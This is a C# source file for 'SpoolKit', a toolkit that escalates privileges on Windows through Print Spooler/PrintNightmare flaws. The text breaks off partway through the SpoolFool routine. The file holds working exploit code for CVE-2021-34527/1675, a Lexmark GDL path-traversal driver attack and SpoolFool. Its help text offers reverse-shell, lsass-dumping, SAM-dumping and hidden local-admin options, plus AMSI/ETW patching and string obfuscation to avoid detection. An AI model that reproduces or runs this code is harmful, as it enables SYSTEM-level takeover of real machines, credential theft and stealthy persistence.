using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.ServiceProcess;
using Microsoft.Win32;

class SpoolKit
{
    // ---- Patch thresholds (per SKU; a single linear build compare across SKUs
    // is wrong — 19044 < 20348 does not mean unpatched). See IsPatched(). ----

    // ---- P/Invoke: winspool.drv ----
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    struct DRIVER_INFO_2
    {
        public uint cVersion;
        public string pName;
        public string pEnvironment;
        public string pDriverPath;
        public string pDataFile;
        public string pConfigFile;
    }

    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool AddPrinterDriverEx(string pName, uint Level, ref DRIVER_INFO_2 pDriverInfo, uint dwFileCopyFlags);

    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool DeletePrinterDriverEx(string pName, string pEnvironment, string pDriverName, uint dwDeleteFlag, uint dwVersionFlag);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    struct PRINTER_INFO_2
    {
        public string pServerName;
        public string pPrinterName;
        public string pShareName;
        public string pPortName;
        public string pDriverName;
        public string pComment;
        public string pLocation;
        public IntPtr pDevMode;
        public string pSepFile;
        public string pPrintProcessor;
        public string pDatatype;
        public string pParameters;
        public IntPtr pSecurityDescriptor;
        public uint Attributes;
        public uint Priority;
        public uint DefaultPriority;
        public uint StartTime;
        public uint UntilTime;
        public uint Status;
        public uint cJobs;
        public uint AveragePPM;
    }

    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern IntPtr AddPrinter(string pName, uint Level, ref PRINTER_INFO_2 pPrinter);

    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool DeletePrinter(IntPtr hPrinter);

    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool AddPrinterConnection(string pName);   // pName = "\\server\share"

    const uint APD_COPY_ALL_FILES = 0x00000004;
    const uint APD_COPY_FROM_DIRECTORY = 0x00000010;
    const uint APD_EXTRA = 0x00008000;          // extra flag used by the canonical PoC
    const uint COPY_FLAGS = APD_COPY_ALL_FILES | APD_COPY_FROM_DIRECTORY | APD_EXTRA;
    const uint DPD_DELETE_UNUSED_FILES = 0x00000001;

    static readonly string HELP_TEXT =
@"SpoolKit - Print Spooler / PrintNightmare local privilege escalation toolkit
===========================================================================

A single C# binary (.NET Framework 4.8) that runs on the target. It detects every
Print Spooler LPE precondition, classifies it (not-vulnerable / vulnerable-not-
exploitable / exploitable / confirmed), and exploits the classic driver-load LPE
to execute a command as NT AUTHORITY\SYSTEM.

WORKFLOW (typical engagement)
  1. detect    SpoolKit.exe [--machine] [--quiet]       # 4-tier classification
  2. confirm   SpoolKit.exe --confirm-exploit           # de-fanged trigger
  3. exploit   SpoolKit.exe --exploit classic [--command whoami /all]
  4. handoff   --dump-creds | --dump-lsass | --add-user u:p | --shell ip:port | --beacon path
  5. cleanup   SpoolKit.exe --cleanup                   # remove all artifacts

EXPLOITATION VECTORS  (--exploit <vector>)
  classic    CVE-2021-34527 / 1675 / config-B1. AddPrinterDriverEx loads the payload
             DLL as SYSTEM. Exploitable when the patch is missing OR the Point-and-Print
             config is weakened (RestrictDriverInstallationToAdministrators=0 + no
             elevation prompt). This is the primary, most-reliable vector.
  gdl        CVE-2021-35449 (BYOVD, Lexmark Universal v2 / Concealed Position). Patches
             the driver's GDL to path-traverse to the payload DLL, loaded by AddPrinter.
             Requires the vulnerable signed driver installed, and (on servers) the
             'Manage Printers' right; it is primarily a client-side / workstation vector.
  spoolfool  CVE-2022-21999. Spool-directory arbitrary write / DLL plant. Requires a
             pre-Feb-2022 build (Server 2022 < 20348.500, Win10 21H2 < 19044.1526,
             Server 2019 < 17763.2458). Detect-only on patched builds.
  all        Try classic -> gdl -> spoolfool in order; stop at the first SYSTEM.

BYOVD DELIVERY (bring your own vulnerable driver — target-side step)
  --byovd <\\server\share>   connect to a malicious print server's shared printer so the
              spooler downloads+installs its vulnerable driver (Concealed Position style:
              Lexmark / Canon TR150 / Ricoh PCL6). Chain with --exploit gdl to exploit it.
  --byovd-creds user:pass    store SMB creds (cmdkey) for the --byovd connection.
  --install-driver acid      install the EMBEDDED Lexmark driver (ACIDDAMAGE) locally —
              for airgapped targets with no print server. Requires admin (pnputil writes
              to the driver store). Chain with --exploit gdl.

HANDOFF (run as SYSTEM after exploitation)
  --command <cmd>    command to run as SYSTEM (default: whoami /all)
  --shell ip:port    PowerShell reverse shell back to ip:port
  --beacon <path>    run an existing exe as SYSTEM (detached, long-running)
  --dump-creds       reg save SAM/SYSTEM/SECURITY for offline secretsdump
  --dump-lsass       comsvcs.dll MiniDump of lsass (needs SeDebugPrivilege)
  --add-user u:p     create a local admin (persistence)

DETECTION / OUTPUT
  --confirm-exploit  de-fanged AddPrinterDriverEx trigger (no payload loaded)
  --machine          machine-readable VERDICT / VECTOR lines
  --quiet            suppress human output; VERDICT + RESULT + exit code only
  --scan <cidr>      remote SMB/445 reachability probe (e.g. 10.0.0.0/24)

MISC
  --evasion          patch AMSI + ETW in-process before exploitation (lab-grade)
  --continue-on-fail run every --exploit vector even after one succeeds
  --cleanup          remove dropped files, driver, printer, restore the GDL
  --help             this help

EXIT CODES
  0 = exploitable / exploited    1 = not exploitable / blocked    2 = error

EXAMPLES
  SpoolKit.exe                                        # detect + classify + context
  SpoolKit.exe --exploit classic --command whoami /all
  SpoolKit.exe --exploit classic --dump-creds
  SpoolKit.exe --exploit classic --shell 10.0.0.1:4444
  SpoolKit.exe --exploit all --machine --quiet        # script across hosts
  SpoolKit.exe --scan 10.0.0.0/24                     # find SMB-reachable hosts

NOTES
  - The spooler runs with a REDUCED SYSTEM token (no SeBackup/SeDebug). The payload
    duplicates a full SYSTEM token from services.exe so --dump-creds/--dump-lsass work.
  - RestrictDriverInstallationToAdministrators only binds NON-admins: an admin can
    always install a driver, so the exploit succeeds as admin regardless of the policy.
  - A non-admin can ADD a driver via the vuln but cannot DeletePrinterDriverEx; the
    payload therefore removes its own driver registration as SYSTEM on the way out.
  - The GDL vector is client-side (workstation); on a server the AddPrinter trigger is
    access-denied for standard users.
";

    static readonly string CMD_PATH = @"C:\Users\Public\~m.tmp";   // fixed: read by the payload DLL
    static readonly string OUT_PATH = @"C:\Users\Public\~m.log";   // fixed: written by the payload DLL
    static readonly string DONE_PATH = @"C:\Users\Public\~m.done"; // spawn marker from the payload
    static readonly string FIN_PATH = @"C:\Users\Public\~m.fin";   // completion marker (sync mode)
    static readonly string DETACH_PATH = @"C:\Users\Public\~m.detach"; // detach flag (shell/beacon)
    static readonly string DRVNAME_PATH = @"C:\Users\Public\~m.drvname"; // driver name for payload-side cleanup
    static readonly string FULLTOK_PATH = @"C:\Users\Public\~m.fulltok"; // force direct full-token spawn (dump-creds/lsass)
    static string Sfx = "";                               // random per-run suffix (set in Main)
    static string DriverTag = "";                         // 4-hex per-run tag (plausible names)
    static string DriverName = "";                        // "Universal PCL6 Driver <tag>"
    static string PayloadPath = "";                       // randomized DLL drop path
    static string DriverPath = "";                        // randomized driver-copy path

    static string RandomSuffix()
    {
        var r = new Random();
        var b = new byte[4];
        r.NextBytes(b);
        return BitConverter.ToString(b).Replace("-", "").ToLower();
    }

    // ---- Output / exit-code plumbing ----
    static bool Quiet = false;
    static bool NeedFullToken = false;   // set by --dump-creds/--dump-lsass/--full-token
    static void Say(string s) { if (!Quiet) Console.WriteLine(s); }
    static void SayML(string s) { Console.WriteLine(s); }   // machine lines always print

    // XOR-encoded string decode (inserted by the payload_build.py SpoolKit.cs
    // transform — every string literal is replaced by an S() call at build time).
    static string S(string b64, byte k)
    {
        byte[] b = Convert.FromBase64String(b64);
        for (int i = 0; i < b.Length; i++) b[i] ^= k;
        return System.Text.Encoding.UTF8.GetString(b);
    }

    enum XResult { Success, Blocked, Error }   // per-vector exploitation outcome

    static int ExitCode = 1;   // 0 = exploitable/exploited, 1 = not, 2 = error
    static void SetExit(XResult r)
    {
        if (r == XResult.Success) ExitCode = 0;
        else if (r == XResult.Error) ExitCode = 2;
        // Blocked leaves ExitCode at its prior value (default 1)
    }

    static int Main(string[] args)
    {
        var opts = ParseArgs(args);
        Quiet = opts.Quiet;
        NeedFullToken = opts.DumpCreds || opts.DumpLsass || opts.FullToken;
        if (opts.Help)
        {
            Console.WriteLine(HELP_TEXT);
            return 0;
        }

        // randomize artifact names for this run (IOC hygiene); names look like
        // plausible driver artifacts instead of random droppers
        Sfx = RandomSuffix();
        DriverTag = Sfx.Substring(0, 4);
        DriverName = "Universal PCL6 Driver " + DriverTag;
        PayloadPath = @"C:\Users\Public\pcl6_" + DriverTag + ".dll";
        DriverPath = @"C:\Users\Public\pcl6_" + DriverTag + ".drv";

        if (opts.Cleanup)
        {
            Cleanup();
            SayML("RESULT\t0");
            return 0;
        }

        // ---- Remote detection mode ----
        if (opts.Scan != null)
        {
            int rc = RemoteScan(opts.Scan);
            SayML("RESULT\t" + rc);
            return rc;
        }

        // ---- Gather facts ----
        string build = GetBuild();
        bool spoolerRunning = IsSpoolerRunning();
        int? restrictDriver = GetDword(PNP_PATH, "RestrictDriverInstallationToAdministrators");
        int? noWarning = GetDword(PNP_PATH, "NoWarningNoElevationOnInstall");
        int? updatePrompt = GetDword(PNP_PATH, "UpdatePromptSettings");
        int? packageOnly = GetDword(PKG_PNP_PATH, "PackagePointAndPrintOnly");
        int? pnpServerList = GetDword(PKG_PNP_PATH, "PackagePointAndPrintServerList");
        var approvedServers = GetApprovedServers();
        int? enableLua = GetDword(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", "EnableLUA");
        var drivers = GetPrinterDrivers();   // for BYOVD / GDL detection

        Say("=== SpoolKit — Print Spooler / PrintNightmare assessment ===");
        Say($"  Target machine : {Environment.MachineName}");
        Say($"  OS build       : {build}");
        Say($"  Print Spooler  : {(spoolerRunning ? "Running" : "Stopped")}");
        Say($"  EnableLUA      : {Fmt(enableLua)}");
        Say("  PointAndPrint policy:");
        Say($"    RestrictDriverInstallationToAdministrators = {Fmt(restrictDriver)}");
        Say($"    NoWarningNoElevationOnInstall              = {Fmt(noWarning)}");
        Say($"    UpdatePromptSettings                       = {Fmt(updatePrompt)}");
        Say("  Package Point-and-Print policy:");
        Say($"    PackagePointAndPrintOnly                   = {Fmt(packageOnly)}");
        Say($"    PackagePointAndPrintServerList             = {Fmt(pnpServerList)}");
        if (approvedServers.Count > 0)
            Say($"    Approved servers                           = {string.Join(", ", approvedServers)}");
        if (drivers.Count > 0)
        {
            Say("  Installed printer drivers:");
            foreach (var d in drivers) Say($"    - {d}");
        }
        Say("");

        // ---- Classification ----
        // "no prompt" = a non-admin can install a driver without a UAC/elevation prompt.
        bool noPrompt = (noWarning == 1) || (updatePrompt == 2);
        bool nonAdminInstall = restrictDriver == 0;   // Restrict absent or 1 = admins only
        bool configWeakened = nonAdminInstall && noPrompt;

        var rows = new List<Row>();
        rows.Add(ClassifyPatchSku("A1", "Driver-load LPE", "CVE-2021-1675", build, "A1", spoolerRunning));

        int maj, ubr;
        TryParseBuild(build, out maj, out ubr);
        bool a2Patched = IsPatched(maj, ubr, "A2");
        bool a2Vulnerable = !a2Patched || configWeakened;
        rows.Add(new Row("A2", "PrintNightmare RCE/LPE", "CVE-2021-34527",
            Tier(a2Vulnerable, spoolerRunning, a2Patched ? "config-weakened" : "patch missing"),
            a2Patched
                ? (configWeakened ? "Restrict=0 + no-prompt" : $"build {build} >= CVE-2021-34527 patch threshold")
                : $"build {build} below the CVE-2021-34527 patch threshold for this SKU"));

        rows.Add(ClassifyPatchSku("A4", "SpoolFool (dir/DLL plant)", "CVE-2022-21999", build, "A4", spoolerRunning));

        string b1Verdict;
        if (configWeakened) b1Verdict = Tier(true, spoolerRunning, "");
        else if (nonAdminInstall || noPrompt) b1Verdict = "VULNERABLE (preconditions partial)";
        else b1Verdict = "not-vulnerable";
        rows.Add(new Row("B1", "Config DLL-load (Point&Print)", "—", b1Verdict,
            $"Restrict={Fmt(restrictDriver)} NoWarning={Fmt(noWarning)} UpdatePrompt={Fmt(updatePrompt)}"));

        // ---- MITM / approved-server spoof (itm4n "PrintNightmare is not Over Yet") ----
        string b5Verdict, b5Evidence;
        if (!nonAdminInstall)
        {
            b5Verdict = "not-vulnerable";
            b5Evidence = $"Restrict={Fmt(restrictDriver)} (drivers admin-only)";
        }
        else if (pnpServerList == 1 && approvedServers.Count > 0)
        {
            b5Verdict = "VULNERABLE (MITM: approved-server list is DNS-spoofable)";
            b5Evidence = "approved servers [" + string.Join(", ", approvedServers) + "] bypassable via DNS spoofing (network attack, detect-only)";
        }
        else if (pnpServerList == 1)
        {
            b5Verdict = "VULNERABLE (MITM: approved-server policy set but list empty)";
            b5Evidence = "PackagePointAndPrintServerList=1 but no servers listed (detect-only)";
        }
        else
        {
            b5Verdict = "VULNERABLE (detect-only; network attack)";
            b5Evidence = "Restrict=0 with no package-PnP server restriction";
        }
        rows.Add(new Row("B5", "MITM / approved-server spoof", "—", b5Verdict, b5Evidence));

        // BYOVD / GDL: exploitable if a known-vulnerable driver is present
        var vulnDrivers = GetVulnerableDrivers(drivers);
        rows.Add(new Row("B3/B4", "BYOVD / GDL traversal", "CVE-2021-35449/38085/19363",
            vulnDrivers.Count > 0 ? "EXPLOITABLE (vulnerable driver present)" : "not-vulnerable (no known-vulnerable driver)",
            vulnDrivers.Count > 0
                ? "installed: " + string.Join(", ", vulnDrivers)
                : "no Concealed-Position driver found (Lexmark / Canon TR150 / Ricoh PCL6)"));

        PrintTable(rows);

        // machine-readable one-line verdicts (for test harnesses)
        if (opts.Machine || opts.Quiet)
            foreach (var r in rows)
                SayML("VERDICT\t" + r.Id + "\t" + r.Verdict);

        // detection-only exit code: 0 if anything is exploitable, else 1
        // (only meaningful when not exploiting/confirming — those override it)
        if (opts.Exploit == null && !opts.Confirm && AnyExploitable(rows)) ExitCode = 0;

        // ---- Context (whoami / admin / privileges) ----
        bool alreadySystem = ReportContext();

        // ---- De-fanged confirmation trigger ----
        if (opts.Confirm)
        {
            Say("=== --confirm-exploit (de-fanged AddPrinterDriverEx) ===");
            bool confirmed = ConfirmExploit();
            if (confirmed) { ExitCode = 0; SayML("EXPLOITED\tconfirm"); }
            Say("");
        }

        // ---- Evasion (AMSI/ETW) ----
        if (opts.Evasion)
            ApplyEvasion();

        // ---- BYOVD remote delivery (target-side: pull a vulnerable driver) ----
        if (opts.Byovd != null)
        {
            Say("=== BYOVD remote delivery ===");
            ByovdDelivery(opts.Byovd, opts.ByovdCreds);
            Say("");
        }

        // ---- Embedded BYOVD driver install (airgapped) ----
        if (opts.InstallDriver != null)
        {
            Say("=== Embedded BYOVD driver install (airgapped) ===");
            InstallEmbeddedDriver(opts.InstallDriver);
            Say("");
        }

        // ---- Exploitation ----
        if (opts.Exploit != null)
        {
            if (alreadySystem)
            {
                Say("[*] already NT AUTHORITY\\SYSTEM — no escalation needed; running the command directly.");
                try { System.Diagnostics.Process.Start("cmd.exe", "/c \"" + opts.Command + "\""); ExitCode = 0; }
                catch (Exception e) { Say($"[!] run failed: {e.Message}"); ExitCode = 2; }
                SayML("RESULT\t" + ExitCode);
                return ExitCode;
            }
            Say("=== Exploitation ===");
            bool detached = opts.Shell != null || opts.Beacon != null;
            ExitCode = 1;   // exploitation result overrides the detection-only signal

            string[] order = opts.Exploit == "all"
                ? new[] { "classic", "gdl", "spoolfool" }
                : new[] { opts.Exploit };

            var results = new Dictionary<string, XResult>();
            foreach (var v in order)
            {
                XResult r;
                switch (v)
                {
                    case "classic":   r = ExploitClassic(opts.Command, detached); break;
                    case "gdl":       r = ExploitGdl(opts.Command, detached); break;
                    case "spoolfool": r = ExploitSpoolFool(opts.Command, detached); break;
                    default:
                        SayML("RESULT\t2");
                        Say($"[!] unknown vector '{v}' (known: classic, gdl, spoolfool, all)");
                        return 2;
                }
                results[v] = r;
                SetExit(r);
                if (r == XResult.Success && !opts.ContinueOnFail)
                    break;
            }

            // per-vector machine summary
            if (opts.Machine || opts.Quiet)
                foreach (var kv in results)
                    SayML("VECTOR\t" + kv.Key + "\t" + kv.Value.ToString().ToLower());
        }

        SayML("RESULT\t" + ExitCode);
        return ExitCode;
    }

    static bool AnyExploitable(List<Row> rows)
    {
        foreach (var r in rows)
            if (r.Verdict.IndexOf("EXPLOITABLE", StringComparison.OrdinalIgnoreCase) >= 0 ||
                r.Verdict.IndexOf("confirmed", StringComparison.OrdinalIgnoreCase) >= 0)
                return true;
        return false;
    }

    // =====================================================================
    // Exploitation
    // =====================================================================

    static bool ConfirmExploit()
    {
        string existing = GetExistingDriverPath();
        if (existing == null) { Say("  [*] no existing printer driver found to probe against."); return false; }
        string driverPath = CopyToTemp(existing);

        // De-fanged: re-add the existing driver under a new name (no payload).
        var di = new DRIVER_INFO_2();
        di.cVersion = 3;
        di.pName = DriverName;
        di.pEnvironment = "Windows x64";
        di.pDriverPath = driverPath;
        di.pDataFile = driverPath;
        di.pConfigFile = driverPath;
        bool ok = AddPrinterDriverEx(null, 2, ref di, COPY_FLAGS);
        int err = Marshal.GetLastWin32Error();
        Say($"  AddPrinterDriverEx(benign) -> {(ok ? "SUCCESS" : "failed")}, GetLastError=0x{err:X8}");
        if (ok)
        {
            Say("  [!] CONFIRMED EXPLOITABLE: a non-admin can add a printer driver.");
            DeletePrinterDriverEx(null, "Windows x64", DriverName, DPD_DELETE_UNUSED_FILES, 2);
        }
        else if ((uint)err == 0x8001011b || err == 5)
            Say("  [*] Patched: driver installation restricted to administrators (RPC_E_ACCESS_DENIED).");
        else
            Say($"  [*] Driver install rejected (error 0x{err:X8}). Patch likely present.");
        Cleanup();
        return ok;
    }

    static XResult ExploitClassic(string command, bool detached)
    {
        string existing = GetExistingDriverPath();
        if (existing == null) { Say("[!] no existing printer driver found (need one for pDriverPath)."); return XResult.Error; }
        string driverPath = CopyToTemp(existing);

        try
        {
            File.WriteAllBytes(PayloadPath, Payload.Dll);
            File.WriteAllText(CMD_PATH, command + "\r\n");
            File.WriteAllText(DRVNAME_PATH, DriverName);   // let the payload clean up its own driver (as SYSTEM)
            if (detached)
                File.WriteAllText(DETACH_PATH, "");
            if (NeedFullToken)
                File.WriteAllText(FULLTOK_PATH, "");
        }
        catch (Exception e) { Say($"[!] drop failed: {e.Message}"); return XResult.Error; }

        var di = new DRIVER_INFO_2();
        di.cVersion = 3;
        di.pName = DriverName;
        di.pEnvironment = "Windows x64";
        di.pDriverPath = driverPath;        // a valid, non-locked driver path
        di.pDataFile = PayloadPath;         // copied by the spooler
        di.pConfigFile = PayloadPath;       // LOADED by the spooler -> DllMain as SYSTEM

        Say($"  [*] loading payload DLL as driver '{di.pName}' ...");
        bool ok = AddPrinterDriverEx(null, 2, ref di, COPY_FLAGS);
        int err = Marshal.GetLastWin32Error();
        Say($"  AddPrinterDriverEx(payload) -> {(ok ? "SUCCESS" : "failed")}, GetLastError=0x{err:X8}");

        if (ok)
        {
            bool ran = false;
            if (detached)
            {
                ran = WaitForSpawn(15000);
                Say(ran
                    ? "  [+] process spawned as SYSTEM (detached; shell/beacon is live)."
                    : "  [+] driver accepted, but no spawn marker appeared.");
            }
            else
            {
                WaitForDone(15000);
                if (File.Exists(OUT_PATH))
                {
                    Say("  [+] command output (SYSTEM):");
                    Say(ReadOutput().Trim());
                    ran = true;
                }
                else
                    Say("  [+] driver accepted, but no output file appeared (DLL may not have run).");
            }
            DeletePrinterDriverEx(null, "Windows x64", DriverName, DPD_DELETE_UNUSED_FILES, 2);
            Cleanup();
            return ran ? XResult.Success : XResult.Error;
        }
        else if ((uint)err == 0x8001011b || err == 5)
            Say("  [-] patched: driver install restricted to administrators.");
        else
            Say($"  [-] exploit failed (error 0x{err:X8}).");
        Cleanup();
        return XResult.Blocked;
    }

    // Copy a file to the temp driver path so the spooler can read it without a
    // sharing violation (the live driver DLL is locked by the running spooler).
    static string CopyToTemp(string source)
    {
        try { File.Copy(source, DriverPath, true); return DriverPath; }
        catch { return source; }
    }

    // Poll for the payload's spawn marker (process is up).
    static bool WaitForSpawn(int timeoutMs)
    {
        int waited = 0;
        while (!File.Exists(DONE_PATH) && waited < timeoutMs)
        {
            System.Threading.Thread.Sleep(250);
            waited += 250;
        }
        return File.Exists(DONE_PATH);
    }

    // Poll for the payload's completion marker (process finished, sync mode).
    static bool WaitForDone(int timeoutMs)
    {
        int waited = 0;
        while (!File.Exists(FIN_PATH) && waited < timeoutMs)
        {
            System.Threading.Thread.Sleep(250);
            waited += 250;
        }
        return File.Exists(FIN_PATH);
    }

    // Read the command output file, tolerating the brief window where the payload's
    // child process has just exited but its redirected stdout handle is still open.
    static string ReadOutput()
    {
        for (int i = 0; i < 5; i++)
        {
            try { return File.ReadAllText(OUT_PATH); }
            catch (IOException) { System.Threading.Thread.Sleep(200); }
            catch { return ""; }
        }
        try { return File.ReadAllText(OUT_PATH); } catch { return ""; }
    }

    // Remove every artifact the toolkit drops/creates. Works both for the current
    // run (same random suffix) and as a standalone --cleanup (scans for the
    // "s????????" pattern + restores the GDL from its backup).
    static void Cleanup()
    {
        try
        {
            var names = new List<string>();
            if (Sfx.Length > 0) names.Add(DriverName);
            names.AddRange(GetPrinterDrivers());
            foreach (var n in names)
                if (n.StartsWith("Universal PCL6 Driver "))
                    try { DeletePrinterDriverEx(null, "Windows x64", n, DPD_DELETE_UNUSED_FILES, 2); } catch { }
        }
        catch { }

        try
        {
            try { File.Delete(CMD_PATH); } catch { }
            try { File.Delete(OUT_PATH); } catch { }
            try { File.Delete(DONE_PATH); } catch { }
            try { File.Delete(FIN_PATH); } catch { }
            try { File.Delete(DETACH_PATH); } catch { }
            try { File.Delete(DRVNAME_PATH); } catch { }
            try { File.Delete(FULLTOK_PATH); } catch { }
            if (Sfx.Length > 0) { try { File.Delete(PayloadPath); } catch { } try { File.Delete(DriverPath); } catch { } }
            foreach (var f in Directory.GetFiles(@"C:\Users\Public", "pcl6_????.*"))
                try { File.Delete(f); } catch { }
        }
        catch { }

        string gdl = Path.Combine(GDL_DIR, GDL_FILE);
        string bak = gdl + ".bak";
        try { if (File.Exists(bak)) File.Copy(bak, gdl, true); } catch { }

        Say("  [*] cleanup complete.");
    }

    // ---- GDL traversal (BYOVD / CVE-2021-35449, Lexmark Universal v2) ----
    static readonly string GDL_DIR = @"C:\ProgramData\Lexmark Universal v2";
    static readonly string GDL_FILE = @"Universal Color Laser.gdl";
    static readonly string GDL_RESDLL = "LMUD1OUE.DLL";

    static XResult ExploitGdl(string command, bool detached)
    {
        string gdl = Path.Combine(GDL_DIR, GDL_FILE);
        if (!File.Exists(gdl))
        {
            Say("[!] vulnerable-driver GDL not found (need the Lexmark driver installed + a printer created).");
            return XResult.Blocked;
        }

        // drop payload + command
        try
        {
            File.WriteAllBytes(PayloadPath, Payload.Dll);
            File.WriteAllText(CMD_PATH, command + "\r\n");
            File.WriteAllText(DRVNAME_PATH, DriverName);   // payload-side driver cleanup (as SYSTEM)
            if (detached)
                File.WriteAllText(DETACH_PATH, "");
            if (NeedFullToken)
                File.WriteAllText(FULLTOK_PATH, "");
        }
        catch (Exception e) { Say($"[!] drop failed: {e.Message}"); return XResult.Error; }

        string content = File.ReadAllText(gdl);
        if (!content.Contains(GDL_RESDLL)) { Say("[!] RESDLL not found in GDL."); return XResult.Blocked; }

        string backup = gdl + ".bak";
        File.Copy(gdl, backup, true);
        string traversal = @"..\..\..\..\..\..\Users\Public\" + Path.GetFileName(PayloadPath);
        File.WriteAllText(gdl, content.Replace(GDL_RESDLL, traversal));
        Say($"  [*] GDL patched: {GDL_RESDLL} -> path traversal to {Path.GetFileName(PayloadPath)}");

        // trigger: create a printer with the driver -> spooler parses the GDL -> loads the DLL as SYSTEM
        bool triggered = TriggerAddPrinter();
        bool ran = false;
        if (triggered)
        {
            if (detached)
            {
                ran = WaitForSpawn(15000);
                Say(ran
                    ? "  [+] process spawned as SYSTEM (detached; shell/beacon is live)."
                    : "  [+] trigger sent, but no spawn marker appeared.");
            }
            else
            {
                WaitForDone(15000);
                if (File.Exists(OUT_PATH))
                {
                    Say("  [+] command output (SYSTEM):");
                    Say(ReadOutput().Trim());
                    ran = true;
                }
                else
                    Say("  [+] trigger sent, but no output file appeared.");
            }
        }
        else
            Say("  [-] AddPrinter trigger failed (server: needs 'Manage Printers'; GDL vector is client-side).");

        try { File.Copy(backup, gdl, true); } catch { }
        Cleanup();
        return ran ? XResult.Success : XResult.Blocked;
    }

    static bool TriggerAddPrinter()
    {
        try
        {
            var pi = new PRINTER_INFO_2();
            pi.pPortName = "LPT1:";
            pi.pDriverName = "Lexmark Universal v2";
            pi.pPrinterName = "PCL6 Printer " + DriverTag;
            pi.pPrintProcessor = "WinPrint";
            pi.pDatatype = "RAW";
            pi.Attributes = 0x00001000 + 0x00000020;   // PRINTER_ATTRIBUTE_LOCAL | PRINTER_ATTRIBUTE_QUEUED
            IntPtr h = AddPrinter(null, 2, ref pi);
            int err = Marshal.GetLastWin32Error();
            Say($"  [*] AddPrinter -> {(h != IntPtr.Zero ? "ok" : "failed")}, GetLastError=0x{err:X8}");
            // give the spooler a moment to parse the (patched) GDL and load the DLL
            System.Threading.Thread.Sleep(1500);
            if (h != IntPtr.Zero) DeletePrinter(h);
            return h != IntPtr.Zero;
        }
        catch (Exception e) { Say($"  [!] trigger failed: {e.Message}"); return false; }
    }

    // ---- SpoolFool (CVE-2022-21999, spool-directory arbitrary write / DLL load) ----
    // Chain (per Oliver Lyak / ly4k SpoolFool):
    //   1. create a base dir, open/create a printer
    //   2. set SpoolDirectory to a UNC path (\\localhost\C$\<base>\<sub>) — bypasses the
    //      "inside driver dir" check via the UNC prefix
    //   3. turn <base> into a junction -> C:\Windows\System32\spool\drivers\x64
    //   4. restart the spooler (load AppVTerminator.dll -> TerminateProcess -> SCM restart)
    //      so the spooler creates <driverdir>\<sub> with writable ACLs for Everyone
    //   5. copy the payload DLL there and load it via SetPrinterDataEx "CopyFiles\Module"
    // Requires a pre-Feb-2022 build (unpatched for CVE-2022-21999).
    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool OpenPrinter(string pPrinterName, out IntPtr phPrinter, ref PRINTER_DEFAULTS pDefault);

    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool ClosePrinter(IntPtr hPrinter);

    [DllImport("winspool.drv", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern int SetPrinterDataEx(IntPtr hPrinter, string pKeyName, string pValueName, int Type, byte[] pData, int cbData);

    // SetPrinterDataEx expects pData as raw bytes and cbData as the BYTE count
    // (for REG_SZ: UTF-16 + null terminator). Passing a `string` with char-count
    // cbData silently truncates the value to half length, which breaks the
    // CopyFiles\Module DLL path. Encode explicitly and pass the true byte count.
    static int SetPrinterDataSz(IntPtr h, string key, string val, string data)
    {
        byte[] b = System.Text.Encoding.Unicode.GetBytes(data + "\0");
        return SetPrinterDataEx(h, key, val, REG_SZ, b, b.Length);
    }

    [DllImport("winspool.drv", CharSet = CharSet.Unicode)]
    static extern bool GetPrinterDriverDirectory(string pName, string pEnv, int Level, System.Text.StringBuilder outPath, int bufferSize, ref int Bytes);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    struct PRINTER_DEFAULTS
    {
        public string pDatatype;
        public IntPtr pDevMode;
        public int DesiredAccess;
    }

    const int PRINTER_ACCESS_ADMINISTER = 0x00000004;
    const int PRINTER_ACCESS_USE = 0x00000008;
    const int STANDARD_RIGHTS_REQUIRED = 0x000F0000;
    const int PRINTER_ALL_ACCESS = STANDARD_RIGHTS_REQUIRED | PRINTER_ACCESS_ADMINISTER | PRINTER_ACCESS_USE;
    const int REG_SZ = 1;

    static XResult ExploitSpoolFool(string command, bool detached)
    {
        int maj, ubr;
        string build = GetBuild();
        TryParseBuild(build, out maj, out ubr);
        bool patched = IsPatched(maj, ubr, "A4");
        if (patched)
        {
            Say($"  [-] SpoolFool patched: build {build} (no exploitation attempt).");
            return XResult.Blocked;
        }
        if (!IsSpoolerRunning())
        {
            Say("  [-] spooler not running; SpoolFool not exploitable.");
            return XResult.Blocked;
        }

        IntPtr hPrinter = IntPtr.Zero;
        bool createdPrinter = false;
        string baseDir = Path.Combine(Path.GetTempPath(), "spk" + Guid.NewGuid().ToString("N").Substring(0, 8));
        string subdir = "sf" + DriverTag;
        string targetDir = "";
        try
        {
            // ---- drop payload + command (payload runs from ~m.tmp as SYSTEM) ----
            File.WriteAllBytes(PayloadPath, Payload.Dll);
            File.WriteAllText(CMD_PATH, command + "\r\n");
            if (detached) File.WriteAllText(DETACH_PATH, "");
            if (NeedFullToken) File.WriteAllText(FULLTOK_PATH, "");

            // ---- driver directory (from GetPrinterDriverDirectory, matching the reference PoC) ----
            var sb = new System.Text.StringBuilder(1024);
            int nd = 0;
            GetPrinterDriverDirectory(null, null, 1, sb, 1024, ref nd);
            string driverDir = sb.ToString().TrimEnd(new char[] { '\\' });
            targetDir = Path.Combine(driverDir, subdir);
            string linkDir = @"\\localhost\C$\" + Path.Combine(baseDir, subdir).Substring(3);
            string targetDll = Path.Combine(targetDir, Path.GetFileName(PayloadPath));

            Say($"  [*] SpoolFool: driver dir = {driverDir}");
            Say($"  [*] SpoolFool: target subdir = {subdir}");

            // ---- open or create the printer (driver is dynamic: any installed driver works) ----
            string printerName = "sfp" + DriverTag;
            string driverName = GetSpoolFoolDriver();
            var defaults = new PRINTER_DEFAULTS { pDatatype = null, pDevMode = IntPtr.Zero, DesiredAccess = PRINTER_ALL_ACCESS };
            if (!OpenPrinter(printerName, out hPrinter, ref defaults) || hPrinter == IntPtr.Zero)
            {
